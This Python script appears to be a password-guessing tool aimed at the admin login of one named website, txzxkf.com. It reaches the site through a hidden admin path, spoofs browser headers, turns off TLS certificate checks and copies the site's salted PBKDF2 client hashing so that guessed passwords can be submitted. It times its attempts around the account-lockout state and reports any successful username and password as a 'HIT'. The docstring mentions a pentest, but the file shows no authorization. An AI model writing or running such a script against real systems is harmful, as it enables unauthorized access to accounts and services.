#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""txzxkf.com RCS 管理端登录探测（按 pentest-stuck-qna Q05，低频限次）。
流程：lock-state（只读）-> login-salt -> PBKDF2-SHA256(250k) -> login-submit。
每次失败后回显 fails/lockedUntil；一旦锁定或命中即停止。
"""
import argparse
import base64
import hashlib
import json
import ssl
import sys
import time
import urllib.error
import urllib.request

BASE = "https://txzxkf.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def req(path, headers=None, body=None, timeout=15):
    h = {"Accept": "application/json", "User-Agent": UA,
         "Origin": BASE, "Referer": BASE + "/mgr-k7v3q9x2tn8w"}
    if headers:
        h.update(headers)
    data = body if isinstance(body, (bytes, type(None))) else body.encode("utf-8")
    r = urllib.request.Request(BASE + path, data=data, headers=h,
                               method="POST")
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=CTX) as resp:
            raw = resp.read().decode("utf-8", "replace")
            return resp.status, raw
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        return e.code, raw


def lock_state(user):
    st, raw = req("/api/rcs/lock-state", {"x-rcs-u": user}, b"")
    try:
        return json.loads(raw)
    except Exception:
        return {"raw": raw, "status": st}


def tx_digest(password, salt_b64, iterations):
    # 前端用 atob() 解码；salt 为去掉 '=' 填充的标准 base64（22 字符 -> 16 字节）
    padded = salt_b64 + "=" * (-len(salt_b64) % 4)
    salt = base64.b64decode(padded)
    dk = hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"), salt,
                             int(iterations), dklen=32)
    return "pbkdf2$sha256$%d$%s$%s" % (
        int(iterations), salt_b64, base64.b64encode(dk).decode("ascii"))


def attempt(user, password):
    before = lock_state(user)
    if int(before.get("lockedUntil") or 0) > int(time.time() * 1000):
        return {"user": user, "skipped": True,
                "reason": "locked-before", "lock_state": before}
    st, raw = req("/api/rcs/login-salt", {"x-rcs-u": user}, b"")
    try:
        salt_obj = json.loads(raw)
    except Exception:
        return {"user": user, "ok": False, "stage": "login-salt",
                "status": st, "raw": raw[:300]}
    if not salt_obj.get("ok"):
        return {"user": user, "ok": False, "stage": "login-salt",
                "status": st, "resp": salt_obj}
    digest = tx_digest(password, salt_obj["salt"], salt_obj["iterations"])
    time.sleep(0.8)
    st2, raw2 = req("/api/rcs/login-submit",
                    {"x-rcs-u": user, "x-rcs-digest": digest}, b"")
    try:
        resp = json.loads(raw2)
    except Exception:
        resp = {"raw": raw2[:300]}
    after = lock_state(user)
    return {"user": user, "ok": bool(resp.get("ok")),
            "submit_status": st2, "resp": resp, "lock_state": after,
            "salt_meta": {"algo": salt_obj.get("algo"),
                          "iterations": salt_obj.get("iterations")}}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--attempts", required=True,
                    help="comma separated user:password pairs in priority order")
    ap.add_argument("--out", required=True)
    ap.add_argument("--max", type=int, default=6)
    args = ap.parse_args()

    pairs = []
    for item in args.attempts.split(","):
        item = item.strip()
        if not item:
            continue
        u, p = item.split(":", 1)
        pairs.append((u, p))

    results = []
    for i, (u, p) in enumerate(pairs[: args.max], 1):
        if i > 1:
            time.sleep(1.5)
        r = attempt(u, p)
        r["password_tried"] = p
        results.append(r)
        print(json.dumps(r, ensure_ascii=False), flush=True)
        if r.get("ok"):
            print("HIT:", u, p, flush=True)
            break
        if r.get("skipped"):
            print("SKIP locked", flush=True)
            break
        lu = int((r.get("resp") or {}).get("lockedUntil") or 0)
        if lu and lu > int(time.time() * 1000):
            print("LOCKED until", lu, flush=True)
            break
        if r.get("stage") == "login-salt":
            print("salt stage failed, stop", flush=True)
            break
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=1)


if __name__ == "__main__":
    main()
